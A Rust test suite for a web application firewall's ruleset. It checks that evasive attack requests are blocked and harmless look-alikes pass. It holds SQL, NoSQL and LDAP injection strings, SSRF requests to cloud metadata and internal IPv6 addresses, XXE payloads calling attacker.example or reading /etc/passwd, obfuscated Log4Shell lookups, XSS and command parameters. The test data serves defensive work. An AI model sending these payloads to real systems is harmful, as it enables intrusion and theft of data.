use waf_core::bytes::Bytes;
use waf_core::{Decision, EngineConfig, ExecutionContext, Program, RequestView, Verdict};

const SHIPPED: &[&str] = &[
    include_str!("../../waf-rules/rules/10-protocol.waf"),
    include_str!("../../waf-rules/rules/20-sqli.waf"),
    include_str!("../../waf-rules/rules/30-xss.waf"),
    include_str!("../../waf-rules/rules/40-traversal.waf"),
    include_str!("../../waf-rules/rules/50-rce.waf"),
    include_str!("../../waf-rules/rules/60-reputation.waf"),
    include_str!("../../waf-rules/rules/70-injection.waf"),
];

fn program() -> Program {
    waf_dsl::compile_str(&SHIPPED.join("\n")).expect("compile shipped ruleset")
}

fn post(prog: &Program, content_type: &str, body: &str) -> Verdict {
    let request = RequestView::builder()
        .method(Bytes::from_static(b"POST"))
        .target(Bytes::from_static(b"/submit"))
        .header(
            Bytes::from_static(b"content-type"),
            Bytes::from(content_type.as_bytes().to_vec()),
        )
        .body(Bytes::from(body.as_bytes().to_vec()))
        .build();
    prog.evaluate(&ExecutionContext::new(request, EngineConfig::default()))
}

fn get(prog: &Program, uri: &str) -> Verdict {
    let request = RequestView::builder()
        .method(Bytes::from_static(b"GET"))
        .target(Bytes::from(uri.as_bytes().to_vec()))
        .build();
    prog.evaluate(&ExecutionContext::new(request, EngineConfig::default()))
}

fn assert_blocked(v: &Verdict, what: &str) {
    assert_eq!(
        v.decision,
        Decision::Block,
        "{what} not blocked: {:?}",
        v.hits
    );
}

fn assert_allowed(v: &Verdict, what: &str) {
    assert_ne!(v.decision, Decision::Block, "{what} blocked: {:?}", v.hits);
}

const FORM: &str = "application/x-www-form-urlencoded";
const JSON: &str = "application/json";

#[test]
fn f3_form_payload_hidden_in_a_json_key() {
    let prog = program();
    assert_blocked(
        &post(&prog, FORM, r#"{"a&id=1' OR '1'='1' -- &x":1}"#),
        "sqli inside a json key",
    );
    assert_allowed(
        &post(
            &prog,
            JSON,
            r#"{"user_name":"bob","display_order":2,"notes":"see you at 10"}"#,
        ),
        "ordinary json keys",
    );
}

#[test]
fn f4_sqli_after_512_tokens_of_padding() {
    let prog = program();
    assert_blocked(
        &get(
            &prog,
            &format!("/s?q={}1'+OR+'1'%3D'1'+--+", "'a'+".repeat(600)),
        ),
        "sqli after padding",
    );
    let prose = "the quick brown fox jumps over the lazy dog and keeps running ".repeat(80);
    assert_allowed(
        &post(&prog, FORM, &format!("comment={}", prose.replace(' ', "+"))),
        "long prose",
    );
}

#[test]
fn f5_nosql_operator_in_a_large_body() {
    let prog = program();
    let pad = "a".repeat(9000);
    assert_blocked(
        &post(
            &prog,
            JSON,
            &format!(r#"{{"pad":"{pad}","user":{{"$ne":null}},"pass":{{"$ne":null}}}}"#),
        ),
        "nosql operators after 8 KiB",
    );
    assert_allowed(
        &post(&prog, JSON, &format!(r#"{{"pad":"{pad}","user":"bob"}}"#)),
        "large ordinary json",
    );
}

#[test]
fn f6_ssrf_url_padded_past_4096_bytes() {
    let prog = program();
    let pad = "a".repeat(5000);
    assert_blocked(
        &post(
            &prog,
            FORM,
            &format!("url=http://169.254.169.254/latest/meta-data/?x={pad}"),
        ),
        "padded metadata url",
    );
    assert_allowed(
        &post(
            &prog,
            FORM,
            &format!("url=https://example.com/docs?x={pad}"),
        ),
        "padded public url",
    );
}

#[test]
fn f7_ldap_injection_padded_past_4096_bytes() {
    let prog = program();
    let pad = "a".repeat(5000);
    let short = post(&prog, FORM, "user=*)(%7C(objectClass%3D*)");
    assert_blocked(&short, "short ldap injection");
    assert_blocked(
        &post(
            &prog,
            FORM,
            &format!("user=*)(%7C(objectClass%3D*)(cn%3D{pad})"),
        ),
        "padded ldap injection",
    );
}

#[test]
fn f10_doctype_with_external_dtd() {
    let prog = program();
    assert_blocked(
        &post(
            &prog,
            "application/xml",
            r#"<?xml version="1.0"?><!DOCTYPE r SYSTEM "http://attacker.example/x.dtd"><r>&x;</r>"#,
        ),
        "doctype system",
    );
    assert_blocked(
        &post(
            &prog,
            "application/xml",
            r#"<?xml version="1.0"?><!DOCTYPE r PUBLIC "-//A//B" "http://attacker.example/x.dtd"><r/>"#,
        ),
        "doctype public",
    );
    assert_blocked(
        &post(
            &prog,
            "application/xml",
            r#"<r xmlns:xi="http://www.w3.org/2001/XInclude"><xi:include href="file:///etc/passwd" parse="text"/></r>"#,
        ),
        "xinclude",
    );
    assert_allowed(
        &post(
            &prog,
            "application/xml",
            r#"<?xml version="1.0"?><order><item>system public</item></order>"#,
        ),
        "plain xml",
    );
}

#[test]
fn f11_prototype_pollution_json_forms() {
    let prog = program();
    assert_blocked(
        &post(
            &prog,
            JSON,
            r#"{"constructor":{"prototype":{"isAdmin":true}}}"#,
        ),
        "constructor.prototype object form",
    );
    assert_blocked(
        &post(&prog, JSON, r#"{"__proto__":{"isAdmin":true}}"#),
        "escaped __proto__ key",
    );
    assert_blocked(
        &post(&prog, JSON, r#"{"a":{"__proto__":{"x":1}}}"#),
        "partly escaped __proto__ key",
    );
    assert_allowed(
        &post(&prog, JSON, r#"{"constructor":"Toyota","prototype":"v2"}"#),
        "car fields named constructor and prototype",
    );
    assert_allowed(
        &post(&prog, JSON, r#"{"title":"café à la \"crème\""}"#),
        "escaped text",
    );
}

#[test]
fn f12_filename_outside_content_disposition() {
    let prog = program();
    let body = "--b\r\nContent-Disposition: form-data; name=\"q\"\r\nX-Note: filename=a.txt\r\n\r\nhttp://169.254.169.254/latest/meta-data/\r\n--b--\r\n";
    assert_blocked(
        &post(&prog, "multipart/form-data; boundary=b", body),
        "fake filename header",
    );
    let body = "--b\r\nContent-Disposition: form-data; name=\"q\"; x=\"filename=a\"\r\n\r\nhttp://169.254.169.254/latest/meta-data/\r\n--b--\r\n";
    assert_blocked(
        &post(&prog, "multipart/form-data; boundary=b", body),
        "filename= inside another parameter",
    );
    let upload = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"page.html\"\r\nContent-Type: text/html\r\n\r\nquarterly report, page one\r\n--b--\r\n";
    assert_allowed(
        &post(&prog, "multipart/form-data; boundary=b", upload),
        "real file upload",
    );
}

#[test]
fn f13_multipart_preamble_and_decoy_boundary() {
    let prog = program();
    let decoy = "--FAKE\r\nContent-Disposition: form-data; name=\"a\"\r\n\r\nhello\r\n--FAKE--\r\n--REAL\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nhttp://169.254.169.254/latest/meta-data/\r\n--REAL--\r\n";
    assert_blocked(
        &post(&prog, "multipart/form-data; boundary=REAL", decoy),
        "decoy boundary",
    );
    let preamble = "this is the preamble, ignored by parsers\r\n--REAL\r\nContent-Disposition: form-data; name=\"q\"\r\n\r\nhttp://169.254.169.254/latest/meta-data/\r\n--REAL--\r\n";
    assert_blocked(
        &post(&prog, "multipart/form-data; boundary=REAL", preamble),
        "preamble",
    );
    let normal = "--REAL\r\nContent-Disposition: form-data; name=\"title\"\r\n\r\nMy holiday -- part one\r\n--REAL\r\nContent-Disposition: form-data; name=\"body\"\r\n\r\n---\r\nnotes\r\n---\r\n--REAL--\r\n";
    assert_allowed(
        &post(&prog, "multipart/form-data; boundary=REAL", normal),
        "normal form with dashes",
    );
}

fn get_with_headers(prog: &Program, headers: &[(&str, &str)]) -> Verdict {
    let mut builder = RequestView::builder()
        .method(Bytes::from_static(b"GET"))
        .target(Bytes::from_static(b"/"));
    for (name, value) in headers {
        builder = builder.header(
            Bytes::from(name.as_bytes().to_vec()),
            Bytes::from(value.as_bytes().to_vec()),
        );
    }
    prog.evaluate(&ExecutionContext::new(
        builder.build(),
        EngineConfig::default(),
    ))
}

#[test]
fn f16_payload_in_a_second_duplicate_header() {
    let prog = program();
    assert_blocked(
        &get_with_headers(
            &prog,
            &[("cookie", "session=abc"), ("cookie", "id=1' OR '1'='1' --")],
        ),
        "sqli in second cookie header",
    );
    assert_blocked(
        &get_with_headers(
            &prog,
            &[("cookie", "a=b"), ("cookie", "c=<script>alert(1)</script>")],
        ),
        "xss in second cookie header",
    );
    assert_blocked(
        &get_with_headers(
            &prog,
            &[
                ("user-agent", "Mozilla/5.0"),
                ("user-agent", "${jndi:ldap://x.example/a}"),
            ],
        ),
        "jndi in second user-agent",
    );
    assert_allowed(
        &get_with_headers(
            &prog,
            &[("cookie", "session=abc; theme=dark"), ("cookie", "lang=fr")],
        ),
        "split cookie headers",
    );
    assert_allowed(
        &get_with_headers(
            &prog,
            &[("accept", "text/html"), ("accept", "application/json")],
        ),
        "repeated accept",
    );
}

#[test]
fn f17_ipv6_spellings_of_internal_addresses() {
    let prog = program();
    for url in [
        "http://[::ffff:7f00:1]:8080/admin",
        "http://[::ffff:a00:5]/",
        "http://[0:0:0:0:0:ffff:127.0.0.1]/",
        "http://[0000::1]/",
    ] {
        assert_blocked(&post(&prog, FORM, &format!("url={url}")), url);
    }
    assert_allowed(
        &post(&prog, FORM, "url=https://[2606:4700:4700::1111]/dns-query"),
        "public ipv6",
    );
}

#[test]
fn f18_sensitive_paths_with_dot_and_double_slash() {
    let prog = program();
    for p in ["/etc//passwd", "/proc/./self/environ", "/etc/./shadow"] {
        assert_blocked(&get(&prog, &format!("/read?file={p}")), p);
    }
    assert_allowed(
        &get(&prog, "/read?file=/var/www/uploads/report.pdf"),
        "ordinary path",
    );
}

#[test]
fn f19_log4shell_in_any_header_and_obfuscated_body() {
    let prog = program();
    assert_blocked(
        &get_with_headers(&prog, &[("x-api-version", "${jndi:ldap://x.example/a}")]),
        "jndi in an arbitrary header",
    );
    assert_blocked(
        &get_with_headers(
            &prog,
            &[("x-forwarded-host", "${${::-j}${::-n}di:ldap://x.example/a}")],
        ),
        "nested lookup in an arbitrary header",
    );
    assert_blocked(
        &post(
            &prog,
            JSON,
            r#"{"q":"${${lower:j}ndi:ldap://x.example/a}"}"#,
        ),
        "nested lookup in a json body",
    );
    assert_allowed(
        &post(&prog, JSON, r#"{"code":"const s = `${a ? `${b}` : c}`;"}"#),
        "javascript template literal",
    );
    assert_allowed(
        &get_with_headers(
            &prog,
            &[
                ("x-request-id", "abc-123"),
                ("accept-language", "fr-FR,fr;q=0.9"),
            ],
        ),
        "ordinary headers",
    );
}

#[test]
fn f26_javascript_url_with_tab_or_entities() {
    let prog = program();
    for q in [
        "%3Ca%20href%3D%22java%09script%3Aalert(document.domain)%22%3Eclick",
        "%3Ca%20href%3D%22java%26%239%3Bscript%3Aalert(1)%22%3Eclick",
        "%3Ca%20href%3D%22%26%23106avascript%3Aalert(1)%22%3Eclick",
        "%3Ca%20href%3D%22%26%23x0000006a%3Bavascript%3Aalert(1)%22%3Eclick",
    ] {
        assert_blocked(&get(&prog, &format!("/s?q={q}")), q);
    }
    assert_allowed(&get(&prog, "/s?q=java%20and%20scripting%20tips"), "prose");
}

#[test]
fn f27_param_names_are_decoded_and_duplicates_kept() {
    let prog = program();
    assert_blocked(
        &get(&prog, "/upload.php?%63md=id"),
        "encoded parameter name",
    );
    assert_blocked(
        &get(&prog, "/upload.php?cmd=&cmd=id"),
        "empty first duplicate",
    );
    assert_allowed(
        &get(&prog, "/index.php?page=2&sort=name"),
        "ordinary php query",
    );
}
